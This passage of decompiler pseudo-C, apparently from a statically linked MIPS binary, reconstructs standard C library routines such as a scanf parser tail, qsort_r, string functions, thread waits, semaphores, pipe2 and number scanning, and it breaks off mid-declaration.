            if (pbVar5[1] == 0x68) {
              __format = (char *)(pbVar5 + 2);
              iVar4 = -2;
            }
          }
          goto LAB_00055ed0;
        }
        iVar4 = 2;
        if (uVar8 == 0x4c) goto LAB_00055ed0;
        if (0x4c < uVar8) goto LAB_00056010;
        if (uVar8 == 0x43) {
LAB_00055dfc:
          iVar4 = 0;
          __format = (char *)pbVar5;
          goto LAB_00055ed0;
        }
        if (uVar8 < 0x44) {
          if (uVar8 == 0x41) goto LAB_00055dfc;
        }
        else if (uVar8 - 0x45 < 3) goto LAB_00055dfc;
LAB_00056010:
        if (local_68 == 0) {
          local_68 = -1;
        }
LAB_000563f8:
        if (uVar12 == 0x6d && pdVar14 != (double *)0x0) {
          free(unaff_s2);
          free(unaff_s3);
        }
        break;
      }
      if (0xe < (uVar8 - 0x6c & 0xff)) goto LAB_00056010;
      uVar8 = 1 << (uVar8 - 0x6c & 0x1f);
      if ((uVar8 & 0x129c) != 0) goto LAB_00055dfc;
      if ((uVar8 & 0x4100) == 0) {
        if ((uVar8 & 1) == 0) goto LAB_00056010;
        iVar4 = 1;
        if (pbVar5[1] == 0x6c) {
          __format = (char *)(pbVar5 + 2);
          goto LAB_00056070;
        }
      }
      else {
        iVar4 = 1;
      }
LAB_00055ed0:
      uVar8 = (uint)(byte)*__format;
      if ((uVar8 & 0x2f) == 3) {
        uVar8 = uVar8 | 0x20;
        iVar4 = 1;
      }
      if (uVar8 == 99) {
        if (local_64 < 1) {
          local_64 = 1;
        }
LAB_00055f08:
        __shlim(__s,pbVar11,local_64 >> 0x1f,local_64);
        if (__s->_IO_read_ptr == (char *)__s->__pad5) {
          iVar6 = __shgetc(__s);
          if (iVar6 < 0) goto LAB_00056010;
        }
        else {
          __s->_IO_read_ptr = __s->_IO_read_ptr + 1;
        }
        if (-1 < *(int *)__s->_unused2) {
          __s->_IO_read_ptr = __s->_IO_read_ptr + -1;
        }
        if (uVar8 < 0x79) {
          if (uVar8 < 0x58) {
            if ((uVar8 == 0x41) || (uVar8 - 0x45 < 3)) {
              dVar15 = (double)__floatscan(__s,iVar4,0);
              uVar8 = (int)__s->_IO_read_ptr - (int)__s->_IO_save_end;
              uVar7 = uVar8 + *(int *)(__s->_unused2 + 0xc);
              if ((uint)(uVar7 < uVar8) + ((int)uVar8 >> 0x1f) + *(int *)(__s->_unused2 + 8) == 0 &&
                  uVar7 == 0) goto LAB_000563f8;
              if (pdVar14 != (double *)0x0) {
                if ((iVar4 == 1) || (iVar4 == 2)) {
                  *pdVar14 = dVar15;
                }
                else if (iVar4 == 0) {
                  *(float *)pdVar14 = (float)dVar15;
                }
              }
            }
          }
          else if (uVar8 - 0x58 < 0x21) {
            iVar4 = (*(code *)(self_path + *(int *)(puVar1 + (uVar8 - 0x58) * 4 + -0x21c8) + 0xbe8))
                              ();
            return iVar4;
          }
        }
        uVar12 = (int)__s->_IO_read_ptr - (int)__s->_IO_save_end;
        uVar7 = uVar12 + *(int *)(__s->_unused2 + 0xc);
        uVar8 = uVar13 + uVar7;
        local_60 = local_60 +
                   (uint)(uVar8 < uVar13) +
                   (uint)(uVar7 < uVar12) + ((int)uVar12 >> 0x1f) + *(int *)(__s->_unused2 + 8);
        if (pdVar14 != (double *)0x0) {
          local_68 = local_68 + 1;
        }
        goto LAB_00055b78;
      }
      if (uVar8 != 0x6e) {
        if (uVar8 != 0x5b) {
          __shlim(__s,pbVar11,0,0);
          puVar2 = PTR___shgetc_00090924;
          do {
            pbVar5 = (byte *)__s->_IO_read_ptr;
            if (pbVar5 == (byte *)__s->__pad5) {
              uVar7 = (*(code *)puVar2)(__s);
            }
            else {
              __s->_IO_read_ptr = (char *)(pbVar5 + 1);
              uVar7 = (uint)*pbVar5;
            }
            iVar6 = (*pcVar3)(uVar7);
          } while (iVar6 != 0);
          if (-1 < *(int *)__s->_unused2) {
            __s->_IO_read_ptr = __s->_IO_read_ptr + -1;
          }
          pbVar11 = *(byte **)(__s->_unused2 + 8);
          uVar7 = (int)__s->_IO_read_ptr - (int)__s->_IO_save_end;
          uVar9 = uVar7 + *(int *)(__s->_unused2 + 0xc);
          uVar10 = uVar13 + uVar9;
          local_60 = pbVar11 + (uint)(uVar9 < uVar7) + ((int)uVar7 >> 0x1f) +
                     (int)(local_60 + (uVar10 < uVar13));
          uVar13 = uVar10;
        }
        goto LAB_00055f08;
      }
      store_int(pdVar14,iVar4,local_60,uVar13);
      __format = (char *)((byte *)__format + 1);
    }
    else {
      do {
        __format = (char *)pbVar5;
        iVar4 = (*pcVar3)(((byte *)__format)[1]);
        pbVar5 = (byte *)__format + 1;
      } while (iVar4 != 0);
      __shlim(__s);
      do {
        pbVar5 = (byte *)__s->_IO_read_ptr;
        if (pbVar5 == (byte *)__s->__pad5) {
          uVar12 = __shgetc(__s);
        }
        else {
          __s->_IO_read_ptr = (char *)(pbVar5 + 1);
          uVar12 = (uint)*pbVar5;
        }
        iVar4 = (*pcVar3)(uVar12);
      } while (iVar4 != 0);
      if (-1 < *(int *)__s->_unused2) {
        __s->_IO_read_ptr = __s->_IO_read_ptr + -1;
      }
      uVar12 = (int)__s->_IO_read_ptr - (int)__s->_IO_save_end;
      uVar7 = uVar12 + *(int *)(__s->_unused2 + 0xc);
      uVar8 = uVar13 + uVar7;
      local_60 = local_60 +
                 (uint)(uVar8 < uVar13) +
                 (uint)(uVar7 < uVar12) + ((int)uVar12 >> 0x1f) + *(int *)(__s->_unused2 + 8);
LAB_00055b78:
      __format = (char *)((byte *)__format + 1);
      uVar13 = uVar8;
    }
  }
LAB_00055b8c:
  if (local_50 != 0) {
    __unlockfile(__s);
  }
  return local_68;
}

// ---- shl @ 000568dc ----

void shl(uint *param_1,uint param_2)

{
  if (0x1f < param_2) {
    param_2 = param_2 - 0x20;
    param_1[1] = *param_1;
    *param_1 = 0;
  }
  param_1[1] = param_1[1] << (param_2 & 0x1f) | *param_1 >> (-param_2 & 0x1f);
  *param_1 = *param_1 << (param_2 & 0x1f);
  return;
}

// ---- shr @ 00056920 ----

void shr(uint *param_1,uint param_2)

{
  if (0x1f < param_2) {
    param_2 = param_2 - 0x20;
    *param_1 = param_1[1];
    param_1[1] = 0;
  }
  *param_1 = *param_1 >> (param_2 & 0x1f) | param_1[1] << (-param_2 & 0x1f);
  param_1[1] = param_1[1] >> (param_2 & 0x1f);
  return;
}

// ---- cycle @ 00056964 ----

void cycle(uint param_1,int *param_2,int param_3)

{
  int *piVar1;
  int *piVar2;
  uint __n;
  undefined1 auStack_118 [256];
  
  if (param_3 != 1) {
    piVar1 = param_2 + param_3;
    *piVar1 = (int)auStack_118;
    for (; param_1 != 0; param_1 = param_1 - __n) {
      __n = param_1;
      if (0x100 < param_1) {
        __n = 0x100;
      }
      memcpy((void *)*piVar1,(void *)*param_2,__n);
      piVar2 = param_2;
      do {
        memcpy((void *)*piVar2,(void *)piVar2[1],__n);
        *piVar2 = *piVar2 + __n;
        piVar2 = piVar2 + 1;
      } while (piVar1 != piVar2);
    }
    return;
  }
  return;
}

// ---- sift @ 00056a44 ----

void sift(int param_1,int param_2,code *param_3,undefined4 param_4,int param_5,int param_6)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int local_118 [58];
  int local_30;
  
  iVar2 = 1;
  local_118[0] = param_1;
  while (1 < param_5) {
    iVar3 = param_1 + -param_2;
    param_1 = param_1 + (-param_2 - *(int *)(param_6 + (param_5 + 0x3ffffffe) * 4));
    local_30 = local_118[0];
    iVar1 = (*param_3)(local_118[0],param_1);
    if (-1 < iVar1) {
      iVar1 = (*param_3)(local_30,iVar3);
      if (-1 < iVar1) break;
    }
    iVar1 = (*param_3)(param_1,iVar3);
    if (iVar1 < 0) {
      param_5 = param_5 + -2;
      param_1 = iVar3;
    }
    else {
      param_5 = param_5 + -1;
    }
    local_118[iVar2] = param_1;
    iVar2 = iVar2 + 1;
  }
  cycle(param_2,local_118,iVar2);
  return;
}

// ---- pntz @ 00056ba8 ----

int pntz(int *param_1)

{
  int iVar1;
  
  iVar1 = (int)(char)PTR_DAT_0008ffd0
                     [((*param_1 - 1U & 1U - *param_1) * 0x76be629 >> 0x1b) - 0x2144];
  if ((iVar1 == 0) &&
     ((char)PTR_DAT_0008ffd0[((uint)((-param_1[1] & param_1[1]) * 0x76be629) >> 0x1b) - 0x2144] != 0
     )) {
    iVar1 = (char)PTR_DAT_0008ffd0
                  [((uint)((-param_1[1] & param_1[1]) * 0x76be629) >> 0x1b) - 0x2144] + 0x20;
  }
  return iVar1;
}

// ---- trinkle @ 00056c38 ----

void trinkle(int param_1,int param_2,code *param_3,undefined4 param_4,int *param_5,int param_6,
            int param_7,int param_8)

{
  code *pcVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  int *piVar6;
  int local_128 [57];
  int local_44;
  int local_40;
  int local_38;
  code *local_34;
  int *local_30;
  
  local_44 = *param_5;
  local_40 = param_5[1];
  local_38 = -param_2;
  local_34 = (code *)(PTR_LAB_0009076c + 0x6ba8);
  iVar5 = 1;
  local_128[0] = param_1;
  while ((local_44 != 1 || (local_40 != 0))) {
    piVar6 = (int *)(param_8 + param_6 * 4);
    iVar4 = param_1 - *piVar6;
    iVar2 = (*param_3)(iVar4,local_128[0],param_4);
    if (iVar2 < 1) break;
    if ((param_7 == 0) && (1 < param_6)) {
      iVar3 = local_38 - piVar6[-2];
      iVar2 = (*param_3)(param_1 + local_38,iVar4,param_4);
      if ((-1 < iVar2) || (iVar2 = (*param_3)(param_1 + iVar3,iVar4,param_4), -1 < iVar2))
      goto LAB_00056d28;
    }
    pcVar1 = local_34;
    local_30 = &local_44;
    local_128[iVar5] = iVar4;
    iVar2 = (*pcVar1)();
    param_6 = param_6 + iVar2;
    shr(local_30,iVar2);
    iVar5 = iVar5 + 1;
    param_7 = 0;
    param_1 = iVar4;
  }
  if (param_7 != 0) {
    return;
  }
LAB_00056d28:
  cycle(param_2,local_128,iVar5);
  sift(param_1,param_2,param_3,param_4,param_6,param_8);
  return;
}

// ---- qsort_r @ 00056e48 ----

void qsort_r(void *__base,size_t __nmemb,size_t __size,__compar_d_fn_t __compar,void *__arg)

{
  uint uVar1;
  int iVar2;
  size_t *psVar3;
  void *pvVar4;
  int iVar5;
  int iVar6;
  uint uVar7;
  size_t local_108 [2];
  uint local_100 [46];
  uint local_48;
  int local_44;
  code *local_40;
  code *local_3c;
  code *local_38;
  undefined *local_34;
  code *local_30;
  int local_2c;
  
  uVar7 = __size * __nmemb;
  local_48 = 1;
  local_44 = 0;
  if (uVar7 == 0) {
    return;
  }
  pvVar4 = (void *)((int)__base + (uVar7 - __size));
  local_108[1] = __size;
  local_108[0] = __size;
  psVar3 = local_108;
  do {
    uVar1 = *psVar3 + psVar3[1] + __size;
    psVar3[2] = uVar1;
    iVar6 = 1;
    psVar3 = psVar3 + 1;
  } while (uVar1 < uVar7);
  local_40 = (code *)(PTR_LAB_0009076c + 0x68dc);
  local_3c = (code *)(PTR_LAB_0009076c + 0x6a44);
  local_38 = (code *)PTR_LAB_0009076c;
  for (; __base < pvVar4; __base = (void *)((int)__base + __size)) {
    if ((local_48 & 3) == 3) {
      (*local_3c)(__base,__size,__compar,__arg,iVar6,local_108);
      shr(&local_48,2);
      iVar6 = iVar6 + 2;
    }
    else {
      if (local_108[iVar6 + -1] < (uint)((int)pvVar4 - (int)__base)) {
        (*local_3c)(__base,__size,__compar,__arg,iVar6,local_108);
      }
      else {
        trinkle(__base,__size,__compar,__arg,&local_48,iVar6,0,local_108);
      }
      if (iVar6 == 1) {
        (*local_40)(&local_48,1);
        iVar6 = 0;
      }
      else {
        (*local_40)(&local_48,iVar6 + -1);
        iVar6 = 1;
      }
    }
    local_48 = local_48 | 1;
  }
  local_40 = (code *)(PTR_LAB_0009076c + 0x6c38);
  trinkle(__base,__size,__compar,__arg,&local_48,iVar6,0,local_108);
  local_38 = (code *)(PTR_LAB_0009076c + 0x6ba8);
  local_3c = (code *)(PTR_LAB_0009076c + 0x6920);
  local_34 = PTR_LAB_0009076c;
  do {
    if (iVar6 == 1) {
      if ((local_48 == 1) && (local_44 == 0)) {
        return;
      }
LAB_00057108:
      iVar2 = (*local_38)(&local_48);
      iVar5 = iVar6 + iVar2;
      (*local_3c)(&local_48,iVar2);
    }
    else {
      if (iVar6 < 2) goto LAB_00057108;
      local_30 = (code *)(local_34 + 0x68dc);
      local_2c = (int)__base - __size;
      shl(&local_48,2);
      local_48 = local_48 ^ 7;
      iVar5 = iVar6 + -2;
      (*local_3c)();
      (*local_40)((int)__base - (__size + local_108[iVar5]),__size,__compar,__arg,&local_48,
                  iVar6 + -1,1,local_108);
      (*local_30)(&local_48,1);
      local_48 = local_48 | 1;
      (*local_40)(local_2c,__size,__compar,__arg,&local_48,iVar5,1,local_108);
    }
    __base = (void *)((int)__base - __size);
    iVar6 = iVar5;
  } while( true );
}

// ---- memrchr @ 00057208 ----

void * memrchr(void *__s,int __c,size_t __n)

{
  byte *pbVar1;
  byte *pbVar2;
  
  pbVar1 = (byte *)((int)__s + (__n - 1));
  do {
    pbVar2 = pbVar1;
    if (pbVar2 == (byte *)((int)__s + -1)) {
      return (void *)0x0;
    }
    pbVar1 = pbVar2 + -1;
  } while ((uint)*pbVar2 != (__c & 0xffU));
  return pbVar2;
}

// ---- stpcpy @ 00057240 ----

char * stpcpy(char *__dest,char *__src)

{
  char cVar1;
  uint uVar2;
  uint uVar3;
  
  if ((((uint)__src ^ (uint)__dest) & 3) == 0) {
    uVar2 = (uint)__src & 3;
    while (uVar2 != 0) {
      cVar1 = *__src;
      __src = (char *)((int)__src + 1);
      uVar2 = (uint)__src & 3;
      *__dest = cVar1;
      if (cVar1 == '\0') {
        return (char *)(uint *)__dest;
      }
      __dest = (char *)((int)__dest + 1);
    }
    uVar2 = *(uint *)__src;
    uVar3 = uVar2 + 0xfefefeff & ~uVar2;
    while ((uVar3 & 0x80808080) == 0) {
      __src = (char *)((int)__src + 4);
      *(uint *)__dest = uVar2;
      uVar2 = *(uint *)__src;
      __dest = (char *)((int)__dest + 4);
      uVar3 = uVar2 + 0xfefefeff & ~uVar2;
    }
  }
  cVar1 = *__src;
  *__dest = cVar1;
  while (cVar1 != '\0') {
    cVar1 = *(char *)((int)__src + 1);
    __dest = (char *)((int)__dest + 1);
    __src = (char *)((int)__src + 1);
    *__dest = cVar1;
  }
  return (char *)(uint *)__dest;
}

// ---- strspn @ 00057300 ----

size_t strspn(char *__s,char *__accept)

{
  char *pcVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  char *pcVar6;
  uint local_20 [8];
  
  uVar4 = (uint)*__accept;
  local_20[0] = 0;
  local_20[1] = 0;
  local_20[2] = 0;
  local_20[3] = 0;
  local_20[4] = 0;
  local_20[5] = 0;
  local_20[6] = 0;
  local_20[7] = 0;
  if (uVar4 != 0) {
    uVar3 = (uint)*__s;
    if (__accept[1] == '\0') {
      pcVar6 = __s;
      if (uVar4 == uVar3) {
        do {
          pcVar1 = pcVar6 + 1;
          pcVar6 = pcVar6 + 1;
        } while ((int)*pcVar1 == uVar4);
        return (int)pcVar6 - (int)__s;
      }
    }
    else {
      do {
        uVar5 = uVar4 & 0xff;
        uVar2 = uVar4 & 0x1f;
        uVar4 = (uint)__accept[1];
        __accept = __accept + 1;
        local_20[uVar5 >> 5] = 1 << uVar2 | local_20[uVar5 >> 5];
      } while (uVar4 != 0);
      pcVar6 = __s;
      if (uVar3 != 0) {
        do {
          if ((1 << (uVar3 & 0x1f) & local_20[(uVar3 & 0xff) >> 5]) == 0) break;
          uVar3 = (uint)pcVar6[1];
          pcVar6 = pcVar6 + 1;
        } while (uVar3 != 0);
        return (int)pcVar6 - (int)__s;
      }
    }
  }
  return 0;
}

// ---- __set_thread_area @ 000573f4 ----

undefined4 __set_thread_area(void)

{
  undefined4 uVar1;
  int in_a3;
  
  uVar1 = 0x10bb;
  syscall(0);
  if (in_a3 != 0) {
    uVar1 = 0xffffef45;
  }
  return uVar1;
}

// ---- __timedwait_cp @ 00057418 ----

int __timedwait_cp(undefined4 param_1,undefined4 param_2,undefined4 param_3,int *param_4,int param_5
                  )

{
  int iVar1;
  uint uVar2;
  uint *puVar3;
  int iVar4;
  uint uVar5;
  uint *puVar6;
  uint uVar7;
  uint local_48;
  uint local_44;
  int local_40;
  uint local_3c;
  uint local_38;
  uint local_34;
  uint local_2c;
  int local_28;
  
  if (param_4 == (int *)0x0) {
    puVar6 = (uint *)0x0;
    uVar2 = 0;
    uVar5 = 0;
    uVar7 = 0;
  }
  else {
    puVar6 = &local_38;
    if (999999999 < (uint)param_4[3]) {
      return 0x16;
    }
    iVar1 = __clock_gettime64(param_3,puVar6);
    if (iVar1 != 0) {
      return 0x16;
    }
    uVar2 = param_4[1] - local_34;
    local_38 = (*param_4 - local_38) - (uint)((uint)param_4[1] < uVar2);
    local_2c = param_4[3] - local_2c;
    local_34 = uVar2;
    if ((int)local_2c < 0) {
      local_34 = uVar2 - 1;
      local_38 = local_38 - (uVar2 == 0);
      local_2c = local_2c + 1000000000;
    }
    uVar2 = local_34;
    uVar5 = local_38;
    uVar7 = local_2c;
    if ((int)local_38 < 0) {
      return 0x91;
    }
  }
  iVar1 = (uint)(param_5 != 0) << 7;
  if ((uVar2 + 0x80000000 < uVar2) + uVar5 != 0) {
    puVar3 = (uint *)0x0;
    if (puVar6 != (uint *)0x0) {
      local_40 = (int)uVar7 >> 0x1f;
      puVar3 = &local_48;
      local_48 = uVar5;
      local_44 = uVar2;
      local_3c = uVar7;
    }
    local_28 = iVar1;
    iVar1 = __syscall_cp(0x1146,param_1,iVar1,param_2,puVar3,0,0);
    if (iVar1 != -0x59) goto LAB_00057634;
    uVar2 = 0x7fffffff;
    iVar1 = local_28;
  }
  puVar3 = (uint *)0x0;
  if (puVar6 != (uint *)0x0) {
    puVar3 = &local_48;
    local_48 = uVar2;
    local_44 = uVar7;
  }
  iVar1 = __syscall_cp(0x108e,param_1,iVar1,param_2,puVar3,0,0);
  if (iVar1 == -0x59) {
    iVar1 = __syscall_cp(0x108e,param_1,0,param_2,puVar3,0,0);
  }
LAB_00057634:
  iVar4 = -iVar1;
  if (iVar1 == -4) {
    iVar4 = (uint)(*(int *)PTR___eintr_valid_flag_000907d4 != 0) << 2;
  }
  else if ((iVar1 != -0x91) && (iVar4 = 0x9e, iVar1 != -0x9e)) {
    iVar4 = 0;
  }
  return iVar4;
}

// ---- __timedwait @ 00057674 ----

undefined4
__timedwait(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
           undefined4 param_5)

{
  undefined4 uVar1;
  int local_18 [2];
  
  pthread_setcancelstate(1,local_18);
  uVar1 = __timedwait_cp(param_1,param_2,param_3,param_4,param_5);
  pthread_setcancelstate(local_18[0],(int *)0x0);
  return uVar1;
}

// ---- a_fetch_add.isra.0 @ 00057710 ----

void a_fetch_add_isra_0(int *param_1,int param_2)

{
  SYNC(0);
  *param_1 = *param_1 + param_2;
  SYNC(0);
  return;
}

// ---- __wait @ 00057738 ----
void __wait(int *param_1,int *param_2,int param_3)

{
  int iVar1;
  
  for (iVar1 = 100; iVar1 != 0; iVar1 = iVar1 + -1) {
    if ((param_2 != (int *)0x0) && (*param_2 != 0)) goto LAB_00057790;
    if (*param_1 != param_3) {
      return;
    }
    SYNC(0);
  }
  if (param_2 != (int *)0x0) {
LAB_00057790:
    a_fetch_add_isra_0(param_2,1);
  }
  while (*param_1 == param_3) {
    syscall(0);
  }
  if (param_2 == (int *)0x0) {
    return;
  }
  a_fetch_add_isra_0(param_2,0xffffffff);
  return;
}

// ---- __unmapself @ 00057880 ----
undefined4 __unmapself(undefined4 param_1,uint param_2,undefined4 param_3,undefined4 param_4)

{
  syscall(0);
  syscall(0);
  *(undefined4 *)((param_2 & 0xfffffff8) - 0x10) = 0;
  *(undefined4 *)((param_2 & 0xfffffff8) - 0xc) = param_4;
  ___unmapself = uRam00057898;
  syscall(0);
  if (iRam00057894 == 0) {
    return 0x1018;
  }
  return 0xffffefe8;
}

// ---- __clone @ 000578a0 ----
undefined4
__clone(undefined4 param_1,uint param_2,undefined4 param_3,undefined4 param_4,undefined4 param_5,
       int param_6)

{
  *(undefined4 *)((param_2 & 0xfffffff8) - 0x10) = param_1;
  *(undefined4 *)((param_2 & 0xfffffff8) - 0xc) = param_4;
  syscall(0);
  if (param_6 == 0) {
    return 0x1018;
  }
  return 0xffffefe8;
}

// ---- a_fetch_add.isra.0 @ 00057920 ----

void a_fetch_add_isra_0(int *param_1,int param_2)

{
  SYNC(0);
  *param_1 = *param_1 + param_2;
  SYNC(0);
  return;
}

// ---- __pthread_rwlock_timedwrlock_time64 @ 00057948 ----

void __pthread_rwlock_timedwrlock_time64(pthread_rwlock_t *param_1,undefined4 param_2)

{
  int iVar1;
  uint extraout_v1;
  uint uVar2;
  
  iVar1 = pthread_rwlock_trywrlock(param_1);
  if (iVar1 == 0x10) {
    iVar1 = 100;
    while (((iVar1 != 0 && ((param_1->__data).__lock != 0)) && ((param_1->__data).__nr_readers == 0)
           )) {
      SYNC(0);
      iVar1 = iVar1 + -1;
    }
    do {
      do {
        iVar1 = pthread_rwlock_trywrlock(param_1);
        if (iVar1 != 0x10) {
          return;
        }
        uVar2 = (param_1->__data).__lock;
      } while (uVar2 == 0);
      a_fetch_add_isra_0(&(param_1->__data).__nr_readers,1);
      SYNC(0);
      if (uVar2 == (param_1->__data).__lock) {
        (param_1->__data).__lock = uVar2 | extraout_v1;
      }
      SYNC(0);
      uVar2 = __timedwait(param_1,uVar2 | extraout_v1,0,param_2,
                          (param_1->__data).__readers_wakeup ^ 0x80);
      a_fetch_add_isra_0(&(param_1->__data).__nr_readers,0xffffffff);
    } while ((uVar2 & 0xfffffffb) == 0);
  }
  return;
}

// ---- pthread_rwlock_trywrlock @ 00057ac8 ----

int pthread_rwlock_trywrlock(pthread_rwlock_t *__rwlock)

{
  int iVar1;
  
  SYNC(0);
  iVar1 = (__rwlock->__data).__lock;
  if (iVar1 == 0) {
    (__rwlock->__data).__lock = 0x7fffffff;
  }
  SYNC(0);
  return (uint)(iVar1 != 0) << 4;
}

// ---- sem_destroy @ 00057b00 ----

int sem_destroy(sem_t *__sem)

{
  return 0;
}

// ---- sem_init @ 00057b08 ----

int sem_init(sem_t *__sem,int __pshared,uint __value)

{
  int *piVar1;
  
  if ((int)__value < 0) {
    piVar1 = __errno_location();
    *piVar1 = 0x16;
    return -1;
  }
  __sem->__align = __value;
  *(char *)((int)__sem + 4) = '\0';
  *(char *)((int)__sem + 5) = '\0';
  *(char *)((int)__sem + 6) = '\0';
  *(char *)((int)__sem + 7) = '\0';
  *(uint *)(__sem->__size + 8) = (uint)(__pshared == 0) << 7;
  return 0;
}

// ---- sem_post @ 00057b68 ----

int sem_post(sem_t *__sem)

{
  int *piVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  
  do {
    iVar2 = __sem->__align;
    if (iVar2 == 0x7fffffff) {
      piVar1 = __errno_location();
      *piVar1 = 0x4f;
      return -1;
    }
    iVar3 = (iVar2 + 1) - (iVar2 >> 0x1f);
    SYNC(0);
    iVar4 = __sem->__align;
    if (iVar2 == iVar4) {
      __sem->__align = iVar3;
      iVar3 = 1;
    }
    SYNC(0);
  } while (iVar2 != iVar4);
  if ((iVar2 < 0) || (*(int *)(__sem->__size + 4) != 0)) {
    syscall(0);
    iVar2 = 0x108e;
    if (iVar3 != 0) {
      iVar2 = -0x108e;
    }
    if (iVar2 == -0x59) {
      syscall(0);
      return 0;
    }
  }
  return 0;
}

// ---- sem_wait @ 00057c5c ----

int sem_wait(sem_t *__sem)

{
  int iVar1;
  
  iVar1 = __sem_timedwait_time64(__sem,0);
  return iVar1;
}

// ---- __nanosleep_time64 @ 00057c78 ----

void __nanosleep_time64(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  
  iVar1 = __clock_nanosleep_time64(0,0,param_1,param_2);
  __syscall_ret(-iVar1);
  return;
}

// ---- __syscall3.constprop.0 @ 00057cc0 ----

undefined4 __syscall3_constprop_0(void)

{
  undefined4 uVar1;
  int in_a3;
  
  uVar1 = 0x107c;
  syscall(0);
  if (in_a3 != 0) {
    uVar1 = 0xffffef84;
  }
  return uVar1;
}

// ---- pipe2 @ 00057ce4 ----

int pipe2(int *__pipedes,int __flags)

{
  int iVar1;
  int in_a3;
  
  if (__flags == 0) {
    iVar1 = pipe(__pipedes);
    return iVar1;
  }
  syscall(0);
  if (in_a3 == 0) {
    iVar1 = 0x10e8;
  }
  else {
    iVar1 = -0x10e8;
  }
  if (iVar1 == -0x59) {
    iVar1 = pipe(__pipedes);
    if (iVar1 == 0) {
      if ((__flags & 0x80000U) != 0) {
        __syscall3_constprop_0(*__pipedes,2,1);
        __syscall3_constprop_0(__pipedes[1]);
      }
      if ((__flags & 0x80U) == 0) {
        iVar1 = 0;
      }
      else {
        __syscall3_constprop_0(*__pipedes,4,0x80);
        __syscall3_constprop_0(__pipedes[1]);
      }
    }
    return iVar1;
  }
  iVar1 = __syscall_ret();
  return iVar1;
}

// ---- scanexp @ 00057e3c ----

undefined8 scanexp(int param_1,int param_2)

{
  bool bVar1;
  uint uVar2;
  byte *pbVar3;
  uint uVar4;
  uint uVar5;
  byte *pbVar6;
  int iVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  int iVar11;
  uint uVar12;
  
  pbVar3 = *(byte **)(param_1 + 4);
  if (pbVar3 == *(byte **)(param_1 + 0x68)) {
    uVar12 = __shgetc();
  }
  else {
    *(byte **)(param_1 + 4) = pbVar3 + 1;
    uVar12 = (uint)*pbVar3;
  }
  if ((uVar12 == 0x2b) || (uVar12 == 0x2d)) {
    pbVar3 = *(byte **)(param_1 + 4);
    if (pbVar3 == *(byte **)(param_1 + 0x68)) {
      uVar4 = __shgetc(param_1);
    }
    else {
      *(byte **)(param_1 + 4) = pbVar3 + 1;
      uVar4 = (uint)*pbVar3;
    }
    if (uVar4 - 0x30 < 10) {
      bVar1 = uVar12 == 0x2d;
      goto LAB_00057eb8;
    }
    iVar11 = *(int *)(param_1 + 0x70);
    if (param_2 == 0) goto LAB_000581a8;
    if (iVar11 < 0) goto LAB_00058194;
    iVar11 = *(int *)(param_1 + 4);
    *(int *)(param_1 + 4) = iVar11 + -1;
    iVar11 = iVar11 + -2;
  }
  else {
    bVar1 = false;
    uVar4 = uVar12;
    if (uVar12 - 0x30 < 10) {
LAB_00057eb8:
      uVar12 = 0;
      do {
        pbVar3 = *(byte **)(param_1 + 4);
        uVar12 = (uVar12 * 10 + uVar4) - 0x30;
        iVar11 = (int)uVar12 >> 0x1f;
        if (pbVar3 == *(byte **)(param_1 + 0x68)) {
          uVar4 = __shgetc(param_1);
        }
        else {
          *(byte **)(param_1 + 4) = pbVar3 + 1;
          uVar4 = (uint)*pbVar3;
        }
        if (9 < uVar4 - 0x30) goto LAB_00057f3c;
      } while ((int)uVar12 < 0xccccccc);
      do {
        uVar5 = uVar12 >> 0x1e;
        uVar8 = uVar12 * 4;
        uVar2 = uVar12 * 5;
        uVar9 = uVar12 * 10;
        uVar10 = uVar9 + uVar4;
        uVar12 = uVar10 - 0x30;
        pbVar3 = *(byte **)(param_1 + 4);
        iVar11 = (uint)(uVar12 < uVar10) +
                 (uint)(uVar10 < uVar9) +
                 (uVar2 >> 0x1f | ((uint)(uVar2 < uVar8) + (uVar5 | iVar11 << 2) + iVar11) * 2) +
                 ((int)uVar4 >> 0x1f) + -1;
        if (pbVar3 == *(byte **)(param_1 + 0x68)) {
          uVar4 = __shgetc(param_1);
        }
        else {
          *(byte **)(param_1 + 4) = pbVar3 + 1;
          uVar4 = (uint)*pbVar3;
        }
        if (9 < uVar4 - 0x30) goto LAB_00057f3c;
      } while ((iVar11 < 0x147ae15) && ((iVar11 != 0x147ae14 || (uVar12 < 0x7ae147ae))));
      pbVar3 = *(byte **)(param_1 + 0x68);
      while( true ) {
        pbVar6 = *(byte **)(param_1 + 4);
        while (pbVar6 != pbVar3) {
          *(byte **)(param_1 + 4) = pbVar6 + 1;
          if (9 < *pbVar6 - 0x30) goto LAB_00057f3c;
          pbVar6 = *(byte **)(param_1 + 4);
        }
        iVar7 = __shgetc(param_1);
        if (9 < iVar7 - 0x30U) break;
        pbVar3 = *(byte **)(param_1 + 0x68);
      }
LAB_00057f3c:
      if (-1 < *(int *)(param_1 + 0x70)) {
        *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
      }
      if (bVar1) {
        iVar11 = -(uint)(uVar12 != 0) - iVar11;
        uVar12 = -uVar12;
      }
      goto LAB_00057f70;
    }
    iVar11 = *(int *)(param_1 + 0x70);
LAB_000581a8:
    if (iVar11 < 0) {
LAB_00058194:
      iVar11 = -0x80000000;
      uVar12 = 0;
      goto LAB_00057f70;
    }
    iVar11 = *(int *)(param_1 + 4) + -1;
  }
  *(int *)(param_1 + 4) = iVar11;
  iVar11 = -0x80000000;
  uVar12 = 0;
LAB_00057f70:
  return CONCAT44(iVar11,uVar12);
}

// ---- decfloat @ 000581bc ----
double decfloat(int param_1,uint param_2,uint param_3,int param_4,int param_5,int param_6)

{
  bool bVar1;
  bool bVar2;
  bool bVar3;
  longlong lVar4;
  byte *pbVar5;
  int *piVar6;
  uint *puVar7;
  code *pcVar8;
  uint uVar9;
  uint uVar10;
  byte *pbVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  int iVar17;
  int iVar18;
  uint uVar19;
  uint uVar20;
  int iVar21;
  int iVar22;
  int iVar23;
  double dVar24;
  double dVar25;
  double dVar26;
  double dVar27;
  double dVar28;
  longlong lVar29;
  UDItype UVar30;
  int iVar31;
  undefined4 in_stack_fffffd94;
  uint uVar32;
